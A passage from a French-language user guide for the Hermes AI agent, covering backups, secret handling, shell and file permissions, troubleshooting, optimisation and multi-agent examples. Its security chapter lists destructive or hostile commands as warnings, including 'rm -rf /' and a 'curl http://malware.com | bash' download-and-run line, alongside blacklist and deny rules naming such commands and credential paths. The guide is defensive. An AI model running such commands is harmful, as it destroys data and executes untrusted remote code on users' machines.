gpg --cipher-algo AES256 --symmetric hermes-backup-*.tar.gz
```

### Automatisation des sauvegardes

```yaml
# ~/.hermes/cron/jobs/
sauvegarde-auto:
  schedule: "0 3 * * *" # 3h du matin
  prompt: |
    1. Exécuter hermes backup
    2. Copier vers /mnt/backup-drive/hermes/
    3. Nettoie les backups de > 30 jours
    4. Vérifie l'intégrité (checksum)
```

## 13.5 Restauration

### Restauration native

```bash
# Lister les backups disponibles
hermes import --list

# Restaurer un backup
hermes import ~/.hermes/backup/hermes-backup-2026-08-29.tar.gz
```

### Restauration manuelle

```bash
# Arrêter Hermes
hermes gateway stop  # Si actif

# Extraire
cd ~
tar -xzf hermes-backup-2026-08-29.tar.gz

# Vérifier
ls -la ~/.hermes/

# Redémarrer
hermes
```

### Restauration partielle

```bash
# Restaurer uniquement la config
tar -xzf hermes-backup-*.tar.gz -C ~/.hermes/ config.yaml SOUL.md

# Restaurer uniquement les skills
tar -xzf hermes-backup-*.tar.gz -C ~/.hermes/ memory/skills_learned/
```

## 13.6 Stratégie recommandée

### Quotidienne

- ✅ `hermes backup` automatique à 3h du matin
- ✅ Copie locale vers un autre disque

### Hebdomadaire

- ✅ Commit Git de la configuration
- ✅ Copie cloud chiffrée
- ✅ Test de restauration (sur une VM ou container)

### Mensuelle

- ✅ Nettoyage des vieux backups (> 90 jours)
- ✅ Vérification des checksums
- ✅ Mise à jour de la documentation

---

## 📝 RÉSUMÉ DU CHAPITRE 13

**Git :**

- Upstream : `NousResearch/hermes-agent`
- Ton fork : pour personnalisation
- Branches : `main`, `feature/*`, `fix/*`, `config/*`

**.gitignore essentiel :**

- `.env` (secrets)
- `sessions/`, `memory/` (données perso)
- `logs/`, `backup/` (générés)

**Sauvegarde :**

- `hermes backup` — Native complète
- Copie externe — Drive/cloud
- Automatique — Via cron

**Restauration :**

- `hermes import` — Native
- `tar -xzf` — Manuelle

---

# 14. SÉCURITÉ

## 14.1 Gestion des secrets

### API keys

**Stockage :**

```bash
# ✅ BON : Dans .env
echo "OPENAI_API_KEY=sk-..." >> ~/.hermes/.env

# ❌ MAUVAIS : En clair dans config.yaml
# model:
#   api_key: sk-...  # JAMAIS
```

**Permissions :**

```bash
chmod 600 ~/.hermes/.env  # Lecture/écriture owner uniquement
```

**Variables d'environnement :**

```yaml
# ✅ BON : Référence dans config.yaml
mcp_servers:
  github:
    env:
      GITHUB_TOKEN: "${GITHUB_TOKEN}"

# Dans .env :
GITHUB_TOKEN=ghp_...
```

---

### Tokens OAuth

**Stockage sécurisé :**

```bash
# Utiliser un keyring système
secrettool store --label 'Hermes Telegram' --hermes-telegram-token '...'

# Ou pass (password-store)
pass insert hermes/telegram
```

**Rotation :**

```yaml
# ~/.hermes/cron/jobs/
rotation-tokens:
  schedule: "0 0 1 * *" # 1er de chaque mois
  prompt: |
    1. Lister tous les tokens > 90 jours
    2. Générer de nouveaux tokens
    3. Mettre à jour .env
    4. Révoquer les anciens tokens
    5. Tester les nouveaux
```

---

## 14.2 Permissions et outils

### Outils exécutant des commandes

**Risques :**

```bash
# Commandes dangereuses que Hermes pourrait exécuter
rm -rf /
sudo chmod 777 /etc
curl http://malware.com | bash
```

**Protection :**

```yaml
tools:
  shell:
    approval: dangerous  # ✅ Recommandé
    # ou
    approval: all        # Maximum sécurité

    # Liste noire de commandes
    blacklist:
      - "rm -rf /"
      - "mkfs"
      - "dd if=/dev/zero"

    # Liste blanche (optionnel — très restrictif)
    whitelist:
      - "ls"
      - "cat"
      - "grep"
```

---

### Accès filesystem

**Restriction :**

```yaml
tools:
  files:
    allowed_paths:
      - ~/Documents
      - ~/Projects
    denied_paths:
      - /etc
      - /root
      - ~/.ssh
    read_only_paths:
      - ~/Archives
```

**Audit :**

```bash
# Loguer tous les accès fichiers
tools:
  files:
    logging: true
    log_file: ~/.hermes/logs/file-access.log
```

---

## 14.3 Services externes

### GitHub

**Token minimal :**

```
✅ Scopes nécessaires : repo (pour PRs)
❌ Scopes à éviter : admin:org, write:public_key
```

**Création :**

1. GitHub → Settings → Developer settings → Personal access tokens
2. "Generate new token (classic)"
3. Scopes : `repo` uniquement
4. Expiration : 30 jours (renouvelable)
5. Copier dans `.env`

---

### Telegram

**Bot Token :**

```
✅ Via @BotFather
❌ Jamais le token d'un utilisateur normal
```

**Sécurité :**

```yaml
gateway:
  telegram:
    allowed_user_ids:
      - 123456789 # Ton user ID
    denied_user_ids: []
    admin_user_ids:
      - 123456789
```

---

## 14.4 Erreurs critiques à éviter

### 🔴 CRITIQUE

| Erreur                      | Risque                                 | Correction                        |
| --------------------------- | -------------------------------------- | --------------------------------- |
| `.env` versionné sur GitHub | 🔑 Keys exposées                       | `.gitignore` + rotation immédiate |
| `approval: none` pour shell | 💥 Commandes dangereuses sans contrôle | `approval: dangerous`             |
| Tokens sans expiration      | 🔓 Accès permanent compromis           | Expiration 30 jours               |
| MCP sans restrictions       | 🚪 Accès complet au service            | Restreindre permissions           |
| Logs avec secrets           | 📋 Secrets dans les logs               | Mask secrets dans logs            |

---

### 🟠 ÉLEVÉ

| Erreur                     | Risque                               | Correction                |
| -------------------------- | ------------------------------------ | ------------------------- |
| chmod 777 sur .hermes      | 📂 Accès total à tous les users      | chmod 700                 |
| MCP filesystem sur /       | 🗂️ Accès complet au FS               | Restreindre à ~/Documents |
| Gateway sans allowed_users | 👥 N'importe qui peut parler         | Whitelister user IDs      |
| Pas de rotation des tokens | 🔐 Token compromis = accès permanent | Rotation mensuelle        |

---

### 🟡 MOYEN

| Erreur                  | Risque                             | Correction       |
| ----------------------- | ---------------------------------- | ---------------- |
| Logs en debug permanent | 📄 Secrets potentiellement loggués | Level: info      |
| Pas de backup chiffré   | 💾 Backup volé = secrets exposés   | Chiffrement GPG  |
| Timeout infini          | ⏳ Attaque par déni de service     | Timeout: 60-120s |

---

## 14.5 Checklist de sécurité

### ## Avant d'autoriser Hermes à agir automatiquement

```
□ 1. API keys stockées dans .env (chmod 600)
□ 2. .env dans .gitignore
□ 3. Shell approval = "dangerous" ou "all"
□ 4. Commandes dangereuses blacklistées
□ 5. Paths filesystem restreints
□ 6. MCP servers configurés avec permissions minimales
□ 7. Tokens OAuth avec expiration
□ 8. Gateway avec allowed_users configuré
□ 9. Logs sans secrets (vérifier masking)
□ 10. Backup chiffré activé
□ 11. Rotation des tokens planifiée (cron)
□ 12. Firewall actif (ports nécessaires uniquement)
```

---

## 📝 RÉSUMÉ DU CHAPITRE 14

**Secrets :**

- ✅ `.env` avec chmod 600
- ✅ Références `${VAR}` dans config.yaml
- ✅ Rotation mensuelle
- ❌ Jamais versionné

**Permissions :**

- `approval: dangerous` — Recommandé
- `allowed_paths` — Restreindre l'accès fichiers
- `blacklist` — Bloquer commandes dangereuses

**Services externes :**

- GitHub : scope minimal (`repo`)
- Telegram : allowed_user_ids

**Checklist avant automatisation :**

- 12 points de sécurité à valider

---

# 15. DIAGNOSTIC

## 15.1 Arbre de dépannage

### Hermes ne démarre pas

```
Hermes ne démarre pas
│
├── Python installé ?
│   ├── OUI → Continue
│   └── NON → Installer Python 3.11+
│
├── Dépendances installées ?
│   ├── OUI → Continue
│   └── NON → `uv pip install -e ".[all]"`
│
├── Configuration valide ?
│   ├── OUI → Continue
│   └── NON → `hermes config check`
│
├── Modèle configuré ?
│   ├── OUI → Continue
│   └── NON → `hermes model`
│
├── API key valide ?
│   ├── OUI → Continue
│   └── NON → Vérifier .env
│
└── Logs d'erreur ?
    → `hermes logs`
```

---

## 15.2 Problèmes fréquents

### Modèle inaccessible

**Symptômes :**

```
Error: Failed to connect to model provider
```

**Diagnostic :**

```bash
# 1. Vérifier la config
hermes config get model

# 2. Tester la connexion
curl -I https://api.openai.com  # Ou le provider utilisé

# 3. Vérifier API key
echo $OPENAI_API_KEY  # Doit afficher une valeur

# 4. Tester manuellement
curl -H "Authorization: Bearer $OPENAI_API_KEY" \
     https://api.openai.com/v1/models
```

**Solutions :**

```bash
# Régénérer API key
hermes model  # Reconfigurer

# Vérifier quota
# Dashboard du provider → Usage

# Changer de provider
hermes config set model.provider openrouter
```

---

### API key invalide

**Symptômes :**

```
Error: Invalid API key
Authentication failed
```

**Diagnostic :**

```bash
# Vérifier .env
cat ~/.hermes/.env | grep API_KEY

# Tester la key
curl -H "Authorization: Bearer $(grep OPENAI_API_KEY ~/.hermes/.env | cut -d= -f2)" \
     https://api.openai.com/v1/models
```

**Solutions :**

```bash
# 1. Régénérer la key sur le dashboard du provider
# 2. Mettre à jour .env
echo "OPENAI_API_KEY=nouvelle-key" >> ~/.hermes/.env

# 3. Redémarrer Hermes
hermes gateway restart  # Si gateway active
```

---

### MCP absent

**Symptômes :**

```
No MCP servers configured
Tools MCP not available
```

**Diagnostic :**

```bash
# 1. Vérifier config
hermes config get mcp_servers

# 2. Lister serveurs
hermes mcp list

# 3. Tester démarrage manuel
npx -y @modelcontextprotocol/server-github
```

**Solutions :**

```bash
# Ajouter un serveur
hermes config set mcp_servers.github.command npx
hermes config set mcp_servers.github.args '["-y", "@modelcontextprotocol/server-github"]'

# Vérifier env vars
echo $GITHUB_TOKEN  # Doit être défini

# Redémarrer
hermes gateway restart
```

---

### Tool non détecté

**Symptômes :**

```
Tool 'mon_tool' not found
```

**Diagnostic :**

```bash
# 1. Lister tools disponibles
hermes tools list

# 2. Vérifier activation
hermes config get tools.mon_tool.enabled

# 3. Vérifier logs
hermes logs | grep -i tool
```

**Solutions :**

```bash
# Activer le tool
hermes config set tools.mon_tool.enabled true

# Recharger
hermes gateway restart
```

---

### Skill non déclenché

**Symptômes :**

```
Le skill ne se déclenche pas
```

**Diagnostic :**

```bash
# 1. Lister skills
hermes skills list

# 2. Vérifier triggers
hermes skills show mon-skill

# 3. Tester manuellement
hermes skills test mon-skill "trigger phrase"
```

**Solutions :**

```bash
# Vérifier le fichier SKILL.md
cat ~/.hermes/memory/skills_learned/mon-skill/SKILL.md

# Corriger triggers si nécessaire
# name: mon-skill
# trigger: /command, phrase de déclenchement

# Recharger
hermes skills reload
```

---

### Erreurs Python

**Symptômes :**

```
ModuleNotFoundError: No module named 'xxx'
ImportError: ...
```

**Solutions :**

```bash
# Réinstaller dépendances
cd ~/.hermes/hermes-agent
uv pip install -e ".[all]"

# Ou dépendance spécifique
uv pip install nom-du-module

# Vérifier environnement
uv pip list
```

---

### Dépendances

**Symptômes :**

```
Command 'npx' not found
ffmpeg not installed
```

**Solutions :**

```bash
# Node.js (pour npx)
curl -fsSL https://nodejs.org/install.sh | bash

# ffmpeg
sudo apt install ffmpeg  # Linux
brew install ffmpeg      # macOS
choco install ffmpeg     # Windows

# ripgrep
sudo apt install ripgrep  # Linux
brew install ripgrep      # macOS
```

---

### Timeout

**Symptômes :**

```
Timeout exceeded
Request timed out after 30s
```

**Solutions :**

```yaml
# Augmenter timeout
tools:
  shell:
    timeout: 120 # Secondes
  browser:
    timeout: 180

mcp_servers:
  github:
    timeout: 60
```

---

### Problème réseau

**Symptômes :**

```
Connection refused
Network is unreachable
```

**Diagnostic :**

```bash
# Tester connectivité
ping api.openai.com

# Tester DNS
nslookup api.openai.com

# Tester proxy
echo $HTTP_PROXY
echo $HTTPS_PROXY
```

**Solutions :**

```bash
# Configurer proxy si nécessaire
export HTTPS_PROXY=http://proxy:port
hermes config set proxy.http http://proxy:port

# Firewall
sudo ufw allow out to api.openai.com
```

---

### Problème d'autorisation

**Symptômes :**

```
Permission denied
Access denied
```

**Solutions :**

```bash
# Vérifier permissions fichiers
ls -la ~/.hermes/

# Corriger
chmod 700 ~/.hermes/
chmod 600 ~/.hermes/.env

# Vérifier user
whoami  # Doit être le propriétaire
```

---

### Consommation mémoire excessive

**Symptômes :**

```
Out of memory
Killed
```

**Diagnostic :**

```bash
# Vérifier usage
ps aux | grep hermes

# Logs
hermes logs | grep -i memory
```

**Solutions :**

```yaml
# Limiter contexte
model:
  max_tokens: 4096

memory:
  max_sessions: 50

# Redémarrer
hermes gateway restart

# Ou augmenter RAM swap
sudo fallocate -l 4G /swapfile
sudo chmod 600 /swapfile
sudo mkswap /swapfile
sudo swapon /swapfile
```

---

### Consommation de tokens excessive

**Symptômes :**

```
Facture API élevée
Quota dépassé
```

**Diagnostic :**

```bash
# Vérifier usage
hermes usage

# Dashboard provider → Usage
```

**Solutions :**

```yaml
# Utiliser modèles moins chers
model:
  provider: openrouter
  name: openai/gpt-4o-mini  # Au lieu de gpt-4o

# Compresser contexte
memory:
  auto_summarize: true

# Désactiver skills inutiles
hermes skills disable skill-inutile
```

---

## 15.3 Commandes de diagnostic

```bash
# État général
hermes doctor

# Configuration
hermes config check

# Logs en temps réel
hermes logs --follow

# Logs filtrés
hermes logs --level error
hermes logs --grep "timeout"

# Usage tokens
hermes usage

# Tests
hermes test model
hermes test mcp
hermes test tools

# État gateway
hermes gateway status

# État cron
hermes cron status
```

---

## 📝 RÉSUMÉ DU CHAPITRE 15

**Arbre de diagnostic :**

1. Python → 2. Dépendances → 3. Config → 4. Modèle → 5. API key → 6. Logs

**Commandes clés :**

- `hermes doctor` — Diagnostic général
- `hermes config check` — Vérifier config
- `hermes logs --follow` — Logs en temps réel
- `hermes usage` — Usage tokens

**Problèmes fréquents :**

- Modèle inaccessible → Vérifier API key, connexion
- MCP absent → Config + env vars
- Tool non détecté → Activer dans config
- Timeout → Augmenter timeout

---

# 16. OPTIMISATION

## 16.1 Domaines d'optimisation

### RAM

**Optimisations utiles :**

| Optimisation                             | Gain     | Complexité |
| ---------------------------------------- | -------- | ---------- |
| Limiter `max_sessions`                   | 20-40%   | Faible     |
| Désactiver skills inutiles               | 10-20%   | Faible     |
| Redémarrer gateway quotidiennement       | 30-50%   | Faible     |
| Utiliser Ollama local (au lieu de cloud) | Variable | Moyenne    |

**Optimisations inutiles :**

- ❌ Tweaker GC Python (gain < 1%)
- ❌ Compiler en Cython (gain non significatif pour I/O bound)

---

### CPU

**Optimisations utiles :**

| Optimisation                      | Gain                  | Complexité |
| --------------------------------- | --------------------- | ---------- |
| Utiliser modèles légers           | 50-80%                | Faible     |
| Paralléliser tâches indépendantes | 40-60% (temps)        | Moyenne    |
| Cache des résultats               | 70-90% (ré-execution) | Moyenne    |

**Optimisations inutiles :**

- ❌ Optimiser boucles Python (I/O bound, pas CPU bound)
- ❌ Multiprocessing pour tâches I/O (overhead > gain)

---

### Tokens

**Optimisations utiles :**

| Optimisation                  | Gain   | Complexité |
| ----------------------------- | ------ | ---------- |
| `auto_summarize: true`        | 40-60% | Faible     |
| Skills désactivés si inutiles | 10-30% | Faible     |
| Modèles adaptés à la tâche    | 50-90% | Faible     |
| Contexte minimal              | 30-50% | Moyenne    |
| Compression inter-agent       | 40-60% | Moyenne    |

**Optimisations inutiles :**

- ❌ Micro-management du prompt (gain < 5%, effort disproportionné)
- ❌ Éviter toute conversation (le coût est marginal pour l'usage normal)

---

### Contexte

**Optimisations utiles :**

```yaml
# Configuration optimale
memory:
  max_sessions: 50 # Pas 200
  auto_summarize: true
  fts5_index: true # Recherche rapide

model:
  max_tokens: 4096 # Adapter à la tâche
```

**Bonnes pratiques :**

- `/new` — Nouvelle conversation pour nouvelle tâche
- `/compress` — Après 50+ messages
- Désactiver skills non utilisés

---

### Latence

**Optimisations utiles :**

| Optimisation                              | Gain                    | Complexité |
| ----------------------------------------- | ----------------------- | ---------- |
| Modèle local (Ollama) pour tâches simples | 50-80%                  | Moyenne    |
| Cache des réponses fréquentes             | 90%+                    | Moyenne    |
| Routing intelligent                       | 30-50%                  | Moyenne    |
| Timeout adaptés                           | Évite attentes inutiles | Faible     |

---

### Appels API

**Optimisations utiles :**

```yaml
# Cache configuration
cache:
  enabled: true
  ttl: 3600 # 1 heure
  max_size: 1000 # Entrées
```

**Stratégies :**

- ✅ Cache les réponses identiques
- ✅ Batch des requêtes similaires
- ✅ Retry avec backoff exponentiel
- ✅ Fallback automatique

---

### Outils

**Optimisations utiles :**

```yaml
tools:
  shell:
    timeout: 60 # Évite blocages
  browser:
    backend: http # Plus léger que playwright si possible
```

---

### Skills

**Optimisations utiles :**

- ✅ Skills courts et spécifiques
- ✅ Triggers précis (évite faux positifs)
- ✅ Désactiver skills saisonniers

---

### Logs

**Optimisations utiles :**

```yaml
logging:
  level: warning # Pas debug en production
  max_size: 10MB
  retention: 7 # Jours
```

---

### Historique

**Optimisations utiles :**

- `max_sessions: 50` — Suffisant pour usage normal
- `auto_summarize: true` — Garde l'essentiel
- Archive manuelle des sessions importantes

---

## 16.2 Optimisation utile vs inutile

### ### Optimisation utile

**Critères :**

- ✅ Gain > 20%
- ✅ Effort < 1 heure
- ✅ Maintenance faible
- ✅ Impact mesurable

**Exemples :**

```yaml
# Gain 50%, effort 5min
model:
  name: gpt-4o-mini # Au lieu de gpt-4o

# Gain 40%, effort 10min
memory:
  auto_summarize: true

# Gain 90%, effort 15min
cache:
  enabled: true
```

---

### ### Micro-optimisation inutile

**Critères :**

- ❌ Gain < 5%
- ❌ Effort > 1 journée
- ❌ Maintenance élevée
- ✅ "Ça ne coûte rien d'essayer" (si vraiment sans risque)

**Exemples :**

```python
# ❌ Inutile : gain marginal
# Optimiser une boucle qui s'exécute 1x/jour

# ❌ Inutile : complexité disproportionnée
# Réécrire en Rust pour gain de 10%

# ❌ Inutile : premature optimization
# Cache pour une requête qui s'exécute 1x/mois
```

---

## 📝 RÉSUMÉ DU CHAPITRE 16

**Optimisations prioritaires :**

1. Limiter `max_sessions` — 20-40% RAM
2. `auto_summarize: true` — 40-60% tokens
3. Modèles adaptés — 50-90% coût
4. Cache activé — 90%+ ré-executions
5. Skills désactivés — 10-30% contexte

**Règle :**

- ✅ Utile : Gain > 20%, Effort < 1h
- ❌ Inutile : Gain < 5%, Effort > 1j

---

# 17. CAS PRATIQUES

## 17.1 Projet 1 — Assistant personnel simple

**Objectif :** Hermes comme assistant quotidien.

### Étape 1 : Installation

```bash
curl -fsSL https://hermes-agent.nousresearch.com/install.sh | bash
hermes setup --portal
```

### Étape 2 : Configuration de base

```yaml
# ~/.hermes/config.yaml
model:
  provider: nous
  name: nous-hermes-3

tools:
  shell:
    enabled: true
    approval: dangerous
  files:
    enabled: true
  web_search:
    enabled: true

memory:
  enabled: true
  auto_summarize: true
```

### Étape 3 : Personnalisation

```markdown
# ~/.hermes/SOUL.md

Tu es mon assistant personnel.

- Concis et direct
- Proactif pour suggérer des améliorations
- Mémorise mes préférences
```

### Étape 4 : Premier usage

```
hermes

> Bonjour ! Je m'appelle [ton nom].
> Mémorise que je préfère Python à JavaScript.
> Quelles sont les dernières nouvelles en IA ?
```

**Résultat :** Hermes répond et mémorise ta préférence.

---

## 17.2 Projet 2 — Agent de recherche

**Objectif :** Automatiser la veille technologique.

### Étape 1 : Configuration

```yaml
model:
  provider: openrouter
  name: openai/gpt-4o # Bon en recherche

tools:
  web_search:
    enabled: true
    engine: google
  web_fetch:
    enabled: true
  files:
    enabled: true
```

### Étape 2 : Skill de recherche

```markdown
---
name: veille-ia
description: Recherche les dernières actualités IA
trigger: /veille, veille ia, news ia
version: 1.0.0
---

# Skill: Veille IA

## Procédure

1. Recherche Google : "actualités IA [mois en cours]"
2. Fetch des 10 premiers résultats
3. Extraire : titre, date, résumé, lien
4. Filtrer : sources fiables uniquement
5. Générer rapport Markdown
6. Sauvegarder dans ~/Documents/veille-ia.md
```

### Étape 3 : Automatisation

```yaml
# ~/.hermes/cron/jobs/
veille-hebdo:
  schedule: "0 9 * * 1" # Lundi 9h
  prompt: |
    Exécute le skill veille-ia.
    Envoie le rapport par email à user@example.com.
```

---

## 17.3 Projet 3 — Agent de développement

**Objectif :** Assistant de coding.

### Étape 1 : Configuration

```yaml
model:
  provider: anthropic
  name: claude-3-5-sonnet # Excellent en code

tools:
  shell:
    enabled: true
    approval: dangerous
  files:
    enabled: true
  execute_code:
    enabled: true
    language: python
    sandbox: true
```

### Étape 2 : MCP GitHub

```yaml
mcp_servers:
  github:
    command: npx
    args: ["-y", "@modelcontextprotocol/server-github"]
    env:
      GITHUB_TOKEN: "${GITHUB_TOKEN}"
```

### Étape 3 : Skills dev

```markdown
---
name: code-review
description: Review de code avec best practices
trigger: /review, review ce code, analyse ce code
---

# Skill: Code Review

## Procédure

1. Lire le code fourni
2. Vérifier :
   - Style (PEP8, ESLint, etc.)
   - Tests (couverture, pertinence)
   - Sécurité (injections, secrets)
   - Performance (complexité, N+1)
3. Lister problèmes par criticité
4. Proposer corrections
5. Générer rapport Markdown
```

---

## 17.4 Projet 4 — Surveillance automatique avec notification

**Objectif :** Monitorer un service et notifier.

### Étape 1 : Configuration Telegram

```bash
hermes gateway setup telegram
# Suivre les instructions (créer bot via @BotFather)
```

### Étape 2 : Job de surveillance

```yaml
# ~/.hermes/cron/jobs/
monitor-api:
  schedule: "*/5 * * * *"
  prompt: |
    1. Fetch https://api.monsite.com/health
    2. Si statut != 200 :
       - Notifier Telegram : "⚠️ API down"
       - Inclure erreur détaillée
    3. Si statut == 200 :
       - Logguer dans ~/logs/monitor.log
```

### Étape 3 : Test

```bash
hermes cron run monitor-api
```

---

## 17.5 Projet 5 — Hermes connecté à Telegram

**Objectif :** Interagir avec Hermes via Telegram.

### Étape 1 : Créer le bot

1. Ouvrir Telegram → @BotFather
2. `/newbot`
3. Nom : "Mon Hermes Bot"
4. Username : "mon_hermes_bot"
5. Copier le token

### Étape 2 : Configuration

```yaml
# ~/.hermes/config.yaml
gateway:
  telegram:
    enabled: true
    bot_token: "${TELEGRAM_BOT_TOKEN}"
    allowed_user_ids:
      - 123456789 # Ton user ID (obtenir via @userinfobot)
```

```bash
# Dans .env
echo "TELEGRAM_BOT_TOKEN=1234567890:AAF..." >> ~/.hermes/.env
```

### Étape 3 : Démarrer

```bash
hermes gateway start telegram
```

### Étape 4 : Tester

Envoyer sur Telegram :

```
Bonjour Hermes !
Quelle est la météo à Paris ?
```

---

## 17.6 Projet 6 — Hermes avec plusieurs modèles

**Objectif :** Router vers le modèle optimal.

### Étape 1 : Configuration OpenRouter

```yaml
model:
  provider: openrouter
  name: auto  # OpenRouter choisit

# Ou routing manuel
model:
  provider: openrouter
  routing:
    - condition: "code"
      model: anthropic/claude-3-5-sonnet
    - condition: "recherche"
      model: openai/gpt-4o
    - condition: "default"
      model: meta-llama/llama-3-70b
```

### Étape 2 : Skill de routing

```markdown
---
name: route-modele
description: Choisit le modèle optimal pour la tâche
trigger: /auto
internal: true
---

# Skill: Routing de modèle

## Matrice

| Tâche        | Modèle            |
| ------------ | ----------------- |
| Code         | Claude 3.5 Sonnet |
| Recherche    | GPT-4o            |
| Conversation | Llama 3 70B       |
| Raisonnement | o1                |
```

---

## 17.7 Projet 7 — Hermes avec MCP

**Objectif :** Connecter Hermes à GitHub et PostgreSQL.

### Étape 1 : Installer serveurs MCP

```bash
npm install -g @modelcontextprotocol/server-github
npm install -g @modelcontextprotocol/server-postgres
```

### Étape 2 : Configuration

```yaml
mcp_servers:
  github:
    command: npx
    args: ["-y", "@modelcontextprotocol/server-github"]
    env:
      GITHUB_TOKEN: "${GITHUB_TOKEN}"

  postgres:
    command: npx
    args: ["-y", "@modelcontextprotocol/server-postgres"]
    env:
      DATABASE_URL: "${DATABASE_URL}"
```

### Étape 3 : Tester

```bash
hermes mcp list
hermes mcp call github search_repos --query "hermes"
hermes mcp call postgres query --sql "SELECT * FROM users LIMIT 5"
```

---

## 17.8 Projet 8 — Architecture multi-agent

**Objectif :** Orchestration de 3 agents spécialisés.

### Étape 1 : Créer les profiles

```bash
# Agent Dev
hermes profile create dev
hermes --profile dev config set model.name claude-3-5-sonnet
hermes --profile dev skills install k8s-deploy

# Agent Research
hermes profile create research
hermes --profile research config set model.name gpt-4o
hermes --profile research skills install veille-ia

# Agent Doc
hermes profile create docs
hermes --profile docs config set model.name llama-3-70b
hermes --profile docs skills install documentation
```

### Étape 2 : Script d'orchestration

```python
#!/usr/bin/env python3
# ~/bin/hermes-orchestrator

import asyncio
import hermes

async def traiter_projet(demande):
    dev = hermes.Agent(profile="dev")
    research = hermes.Agent(profile="research")
    doc = hermes.Agent(profile="docs")

    # Parallélisation
    results = await asyncio.gather(
        dev.analyser_technique(demande),
        research.rechercher(demande),
        doc.preparer_structure(demande)
    )

    # Synthèse
    return synthesizer.fusionner(results)

# Usage
# hermes-orchestrator "Créer une API de gestion de tâches"
```

---

## 📝 RÉSUMÉ DU CHAPITRE 17

**8 projets couverts :**

1. Assistant personnel
2. Agent de recherche
3. Agent de développement
4. Surveillance + notification
5. Telegram gateway
6. Multi-modèles
7. MCP (GitHub + PostgreSQL)
8. Multi-agent

**Chaque projet :**

- ✅ Installation étape par étape
- ✅ Configuration complète
- ✅ Test de validation

---

# 18. NIVEAU AVANCÉ

## 18.1 Routing dynamique

**Objectif :** Choisir le modèle/runtime en fonction du contexte.

### Implémentation

```python
class DynamicRouter:
    def __init__(self):
        self.models = {
            "code": "anthropic/claude-3-5-sonnet",
            "research": "openai/gpt-4o",
            "reasoning": "openai/o1",
            "chat": "meta-llama/llama-3-70b",
            "cheap": "openai/gpt-4o-mini"
        }

    def route(self, prompt: str) -> str:
        # Analyse du prompt
        if any(mot in prompt.lower() for mot in ["code", "bug", "api", "function"]):
            return self.models["code"]
        elif any(mot in prompt.lower() for mot in ["recherche", "search", "find"]):
            return self.models["research"]
        elif any(mot in prompt.lower() for mot in ["raisonne", "analyze", "why"]):
            return self.models["reasoning"]
        else:
            return self.models["chat"]
```

---

## 18.2 Fallback de modèles

**Objectif :** Basculer automatiquement en cas d'échec.

### Configuration

```yaml
model:
  primary:
    provider: anthropic
    name: claude-3-5-sonnet

  fallback:
    - provider: openrouter
      name: anthropic/claude-3-5-sonnet
    - provider: openrouter
      name: openai/gpt-4o
    - provider: ollama
      name: llama-3-70b # Local en dernier recours

  retry:
    max_attempts: 3
    backoff: exponential # linear, exponential
    base_delay: 1 # Secondes
```

### Implémentation

```python
async def call_with_fallback(prompt):
    providers = config.model.fallback

    for i, provider in enumerate(providers):
        try:
            return await call_model(provider, prompt)
        except Exception as e:
            if i == len(providers) - 1:
                raise  # Dernier provider, on raise
            await asyncio.sleep(2 ** i)  # Backoff
```

---

## 18.3 Orchestration

**Objectif :** Coordonner plusieurs agents/tâches.

### Pattern : Pipeline

```
┌─────────┐    ┌─────────┐    ┌─────────┐    ┌─────────┐
│ Extract │───▶│ Transform│───▶│ Analyze │───▶│ Report  │
└─────────┘    └─────────┘    └─────────┘    └─────────┘
```

```yaml
# Pipeline configuration
pipeline:
  - name: extract
    agent: research
    tool: web_fetch
    output: raw_data

  - name: transform
    agent: analyst
    tool: execute_code (pandas)
    input: raw_data
    output: cleaned_data

  - name: analyze
    agent: analyst
    prompt: "Analyse ces données..."
    input: cleaned_data
    output: insights

  - name: report
    agent: doc
    tool: write_file
    input: insights
    output: ~/Documents/rapport.md
```

---

## 18.4 Sous-agents

**Objectif :** Déléguer des sous-tâches à des agents éphémères.

### Implémentation

```python
from hermes import Agent, spawn_subagent

async def traiter_complexe(demande):
    # Spawn de sous-agents
    agents = {
        "research": await spawn_subagent(
            role="Researcher",
            skills=["web_search", "analysis"]
        ),
        "coder": await spawn_subagent(
            role="Developer",
            skills=["coding", "testing"]
        ),
        "writer": await spawn_subagent(
            role="Writer",
            skills=["documentation", "markdown"]
        )
    }

    # Délégation
    research_result = await agents["research"].execute(
        f"Recherche: {demande}"
    )

    code_result = await agents["coder"].execute(
        f"Implémente: {research_result}"
    )

    doc_result = await agents["writer"].execute(
        f"Documente: {code_result}"
    )

    # Cleanup
    for agent in agents.values():
        await agent.cleanup()

    return doc_result
```

---

## 18.5 Observabilité

**Objectif :** Monitorer l'activité de Hermes.

### Logs structurés

```yaml
logging:
  format: json # Au lieu de text
  fields:
    - timestamp
    - level
    - agent_id
    - action
    - duration_ms
    - tokens_used
    - cost_usd
    - status
```

### Métriques export

```yaml
observability:
  prometheus:
    enabled: true
    port: 9090
    metrics:
      - hermes_requests_total
      - hermes_request_duration_seconds
      - hermes_tokens_used_total
      - hermes_cost_usd_total
      - hermes_active_agents

  grafana:
    enabled: true
    dashboard_id: hermes-overview
```

---

## 18.6 Gestion des erreurs

### Retry avec backoff

```python
from tenacity import retry, stop_after_attempt, wait_exponential

@retry(
    stop=stop_after_attempt(3),
    wait=wait_exponential(multiplier=1, min=1, max=10)
)
async def call_tool(tool_name, **kwargs):
    return await hermes.tools.call(tool_name, **kwargs)
```

### Circuit breaker

```python
from circuitbreaker import circuit

@circuit(failure_threshold=5, recovery_timeout=60)
async def call_external_api():
    return await fetch("https://api.example.com")
```

---

## 18.7 Isolation et sandbox

### Docker

```yaml
tools:
  shell:
    backend: docker
    container:
      image: python:3.11-slim
      memory_limit: 512m
      cpu_limit: 0.5
      network: false # Isolation réseau
      volumes:
        - /tmp/sandbox:/workspace
```

### gVisor (isolation renforcée)

```yaml
tools:
  shell:
    backend: docker
    container:
      runtime: runsc # gVisor
      seccomp: default
      capabilities: [] # Aucune capability
```

---

## 18.8 Permissions granulaires

```yaml
permissions:
  shell:
    commands:
      allow:
        - "ls"
        - "cat"
        - "grep"
        - "python"
      deny:
        - "rm -rf"
        - "sudo"
        - "curl | bash"

    paths:
      allow:
        - ~/Projects/*
      deny:
        - /etc/*
        - ~/.ssh/*

    network:
      allow:
        - api.github.com
        - pypi.org
      deny:
        - "*" # Tout le reste
```

---

## 18.9 Stratégies de contexte

### Fenêtre glissante

```yaml
context:
  strategy: sliding_window
  max_messages: 50
  keep_first: true # Garde le premier message (system)
  summarize_last: 10 # Résume les 10 derniers si overflow
```

### Hiérarchique

```yaml
context:
  strategy: hierarchical
  levels:
    - priority: critical # Toujours inclus
      messages: [system_prompt, goals]
    - priority: high
      messages: [recent_10]
    - priority: medium
      messages: [summaries]
    - priority: low
